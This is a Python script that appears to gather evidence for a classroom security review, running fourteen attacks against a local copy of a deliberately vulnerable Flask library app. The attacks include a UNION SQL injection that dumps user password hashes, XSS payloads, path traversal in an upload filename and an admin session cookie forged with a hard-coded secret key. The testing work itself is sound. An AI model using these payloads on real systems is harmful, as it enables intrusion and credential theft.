"""Reproducible evidence for the Week 6 code review, run against a LOCAL copy of LibraryLab
using Flask's built-in test client (no network traffic, nothing leaves the machine)."""
import hashlib, io, os, re, subprocess, sys

APP_DIR = sys.argv[1]
sys.path.insert(0, APP_DIR)
os.chdir(APP_DIR)
subprocess.run([sys.executable, "init_db.py"], check=True, capture_output=True)
import app as ll  # noqa: E402

app = ll.app
app.testing = True
out = []
def log(title, detail):
    out.append(f"[{title}] {detail}")

def text(r):
    return r.get_data(as_text=True)

# E1 - SQL injection in /search (UNION dumps users table)
c = app.test_client()
payload = "zzz' UNION SELECT id, username, password, email, role FROM users--"
r = c.get("/search", query_string={"q": payload})
hit = re.findall(r"<li><a href=\"/book/\d+\">([^<]+)</a> – ([0-9a-f]{32})</li>", text(r))
log("E1 SQLi /search", f"HTTP {r.status_code}; UNION payload returned {len(hit)} user rows: " + ", ".join(f"{u}:{h[:8]}…" for u, h in hit))

# E2 - Reflected XSS in search.html (q|safe)
r = c.get("/search", query_string={"q": "<script>alert(1)</script>"})
log("E2 Reflected XSS", f"raw <script> reflected unescaped: {'<script>alert(1)</script>' in text(r)}")

# E3 - Stored XSS via review (r.text|safe)
c2 = app.test_client()
c2.post("/login", data={"username": "omar", "password": "password"})
c2.post("/book/2", data={"text": "<img src=x onerror=alert(document.domain)>"})
r = app.test_client().get("/book/2")
log("E3 Stored XSS", f"anonymous visitor receives unescaped <img onerror>: {'<img src=x onerror=alert(document.domain)>' in text(r)}")

# E4 - IDOR /loans/<id> without login
r = app.test_client().get("/loans/3")
m = re.search(r"Email: ([^ ]+) · Phone: (\d+)", text(r))
log("E4 IDOR /loans/3 (not logged in)", f"HTTP {r.status_code}; leaked email={m.group(1)} phone={m.group(2)}" if m else f"HTTP {r.status_code}")

# E5 - /admin reachable by a member (role not checked)
r = c2.get("/admin")
log("E5 /admin as member 'omar'", f"HTTP {r.status_code}; page shows password hashes: {bool(re.search(r'[0-9a-f]{32}', text(r)))}")

# E6 - /admin/add_book with no authentication + unrestricted upload
anon = app.test_client()
r = anon.post("/admin/add_book", data={"title": "Injected", "author": "x", "isbn": "1", "year": "2026",
              "cover": (io.BytesIO(b"<script>alert('stored via upload')</script>"), "evil.html")},
              content_type="multipart/form-data")
saved = os.path.exists(os.path.join(APP_DIR, "uploads", "evil.html"))
r2 = anon.get("/uploads/evil.html")
log("E6 Unauth add_book + upload", f"POST HTTP {r.status_code} (no session); evil.html saved={saved}; served back as {r2.headers.get('Content-Type')}")

# E6b - Path traversal through the uploaded filename (written OUTSIDE uploads/)
probe = os.path.join(APP_DIR, "traversal_probe.txt")
r = anon.post("/admin/add_book", data={"title": "T", "author": "x", "isbn": "1", "year": "2026",
              "cover": (io.BytesIO(b"written outside uploads/"), "../traversal_probe.txt")},
              content_type="multipart/form-data")
log("E6b Path traversal in upload filename", f"filename='../traversal_probe.txt' -> file created in app root (outside uploads/): {os.path.exists(probe)}")
if os.path.exists(probe):
    os.remove(probe)

# E7 - Weak unsalted MD5 hashing
h = hashlib.md5(b"password").hexdigest()
log("E7 MD5 unsalted", f"omar's stored hash == md5('password') == {h} (identical for every user with that password)")

# E8 - Hard-coded SECRET_KEY lets anyone forge a session cookie
from flask.sessions import SecureCookieSessionInterface  # noqa: E402
ser = SecureCookieSessionInterface().get_signing_serializer(app)
forged = ser.dumps({"user_id": 1, "role": "admin"})
f = app.test_client()
f.set_cookie("session", forged)
r = f.get("/admin")
log("E8 Forged session (SECRET_KEY='library123')", f"forged cookie for user_id=1 -> /admin HTTP {r.status_code}; logged in as admin: {'Logged in as <b>admin</b>' in text(r)}")

# E9 - User enumeration via distinct login errors
a = text(app.test_client().post("/login", data={"username": "nobody", "password": "x"}))
b = text(app.test_client().post("/login", data={"username": "sara", "password": "x"}))
log("E9 User enumeration", f"unknown user -> 'Unknown username' {'Unknown username' in a}; real user -> 'Wrong password for sara' {'Wrong password for sara' in b}")

# E10 - CSRF: state-changing GET /borrow and POST forms without tokens
r = c2.get("/borrow/4")
log("E10 CSRF", f"GET /borrow/4 creates a loan with no token: HTTP {r.status_code} -> {r.headers.get('Location')}; forms contain csrf_token: {'csrf' in text(c2.get('/admin')).lower()}")

# E11 - Logout leaves role in session
lc = app.test_client()
lc.post("/login", data={"username": "admin", "password": "admin123"})
lc.get("/logout")
with lc.session_transaction() as s:
    log("E11 Incomplete logout", f"session after logout = {dict(s)}")

# E12 - No session regeneration (session fixation surface)
log("E12 Session handling", "login() only adds keys to the existing signed cookie; no session.clear()/rotation, no expiry configured "
    f"(PERMANENT_SESSION_LIFETIME={app.config['PERMANENT_SESSION_LIFETIME']}, SESSION_COOKIE_SECURE={app.config['SESSION_COOKIE_SECURE']})")

# E13 - Debug mode
src = open(os.path.join(APP_DIR, "app.py"), encoding="utf-8").read()
run_line = [l.strip() for l in src.splitlines() if "app.run(" in l]
log("E13 Run configuration (local working copy)", f"{run_line}  (starter ZIP line 182 is: app.run(host=\"127.0.0.1\", port=5000, debug=True))")

# E14 - Weak/default credentials accepted (no password policy)
r = app.test_client().post("/register", data={"username": "t1", "password": "1", "email": "", "phone": ""})
log("E14 No password policy", f"registration with 1-char password -> HTTP {r.status_code} redirect to {r.headers.get('Location')}")

# cleanup the uploaded test file
try:
    os.remove(os.path.join(APP_DIR, "uploads", "evil.html"))
except OSError:
    pass
print("\n".join(out))
